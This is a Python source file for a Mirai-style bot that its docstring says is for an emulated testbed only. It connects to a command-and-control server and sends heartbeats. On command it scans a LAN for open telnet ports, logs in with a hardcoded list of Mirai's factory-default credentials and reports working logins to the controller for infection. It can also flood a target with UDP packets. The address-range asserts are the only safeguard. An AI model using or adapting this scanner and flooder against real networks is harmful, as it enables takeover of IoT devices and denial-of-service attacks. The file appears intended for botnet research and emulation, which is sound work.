"""Mirai-style bot with a benign payload, for the emulated testbed only.

It reproduces Mirai's network behaviour, not its code: a C2 connection with periodic heartbeats; on command,
a telnet scanner that probes random addresses (here restricted to the run's own /24 LAN, ports 23 and 2323)
and tries a few factory-default credentials on open ports, reporting working ones to the C2 so that the
loader can infect them; and on command a UDP flood towards the run's sink address. Nothing is installed,
deleted or persisted; the process dies with the testbed.

Usage: python3 bot.py C2_IP C2_PORT NAME LAN_PREFIX [quiet]   (e.g. 10.81.0.; quiet: heartbeat every 60-120 s)"""
import random, socket, sys, threading, time

C2, PORT, NAME, PFX = sys.argv[1], int(sys.argv[2]), sys.argv[3], sys.argv[4]
BEAT = (60, 120) if len(sys.argv) > 5 and sys.argv[5] == 'quiet' else (10, 20)
assert PFX.startswith('10.') and PFX.count('.') == 3, 'scanner is confined to the testbed LAN'
assert C2.startswith('198.18.') or C2.startswith('198.19.'), 'C2 must be the testbed address'
CREDS = [('root', 'xc3511'), ('root', 'vizxv'), ('admin', 'admin'), ('root', 'admin'), ('root', '888888'),
         ('root', 'default'), ('admin', '1234'), ('user', 'user'), ('root', '12345'), ('support', 'support')]
rng = random.Random()
lock = threading.Lock(); state = dict(scan=0.0, scan_until=0.0, udp_until=0.0, pps=0, sink=None)
tried = set()


def send(s, msg):
    with lock:
        s.sendall((msg + '\n').encode())


def telnet_try(ip, port, u, p):
    try:
        s = socket.create_connection((ip, port), timeout=3); s.settimeout(3)
        buf = b''

        def until(*keys):
            nonlocal buf
            t = time.time() + 4
            while time.time() < t:
                try:
                    b = s.recv(1024)
                except socket.timeout:
                    break
                if not b:
                    break
                b = bytes(x for x in b if x < 128 or x == 255)
                # refuse every telnet option the server offers
                out = bytearray(); i = 0
                while i < len(b):
                    if b[i] == 255 and i + 2 < len(b):
                        out += bytes([255, 252 if b[i + 1] == 253 else 254, b[i + 2]]); i += 3
                    else:
                        buf += bytes([b[i]]); i += 1
                if out:
                    s.sendall(out)
                if any(k in buf for k in keys):
                    return True
            return False
        if not until(b'login:'):
            s.close(); return False
        s.sendall(u.encode() + b'\r\n')
        until(b'assword')
        s.sendall(p.encode() + b'\r\n'); buf = b''
        until(b'#', b'incorrect')
        good = b'#' in buf and b'incorrect' not in buf
        s.close(); return good
    except OSError:
        return False


def scanner(c2):
    while True:
        if state['scan'] <= 0 or time.time() > state['scan_until']:
            time.sleep(0.5); continue
        ip = PFX + str(rng.randint(2, 254)); port = 23 if rng.random() < 0.9 else 2323
        try:
            s = socket.create_connection((ip, port), timeout=0.6); s.close(); open_ = True
        except OSError:
            open_ = False
        if open_ and (ip, port) not in tried:
            tried.add((ip, port))
            for u, p in rng.sample(CREDS, 4):         # Mirai tries a few random entries per target
                if telnet_try(ip, port, u, p):
                    send(c2, f'FOUND {ip} {port} {u} {p}'); break
        time.sleep(1.0 / state['scan'])


def flooder():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); data = bytes(512)
    while True:
        if time.time() > state['udp_until'] or not state['sink']:
            time.sleep(0.5); continue
        try:
            s.sendto(data, (state['sink'], 9))
        except OSError:
            pass
        time.sleep(1.0 / state['pps'])


def main():
    while True:
        try:
            c2 = socket.create_connection((C2, PORT), timeout=10); c2.settimeout(None)
            send(c2, f'HELLO {NAME}')
            threading.Thread(target=scanner, args=(c2,), daemon=True).start()
            threading.Thread(target=flooder, daemon=True).start()

            def beat():
                while True:
                    time.sleep(rng.uniform(*BEAT)); send(c2, 'PING')
            threading.Thread(target=beat, daemon=True).start()
            f = c2.makefile()
            for line in f:
                p = line.split()
                if not p:
                    continue
                if p[0] == 'SCAN':        # SCAN rate seconds
                    state['scan'] = float(p[1]); state['scan_until'] = time.time() + float(p[2])
                elif p[0] == 'UDP':       # UDP sink seconds pps
                    assert p[1].startswith('198.18.') or p[1].startswith('198.19.')
                    state['sink'] = p[1]; state['udp_until'] = time.time() + float(p[2]); state['pps'] = float(p[3])
                elif p[0] == 'STOP':
                    state['scan_until'] = state['udp_until'] = 0
            return
        except OSError:
            time.sleep(5)


main()
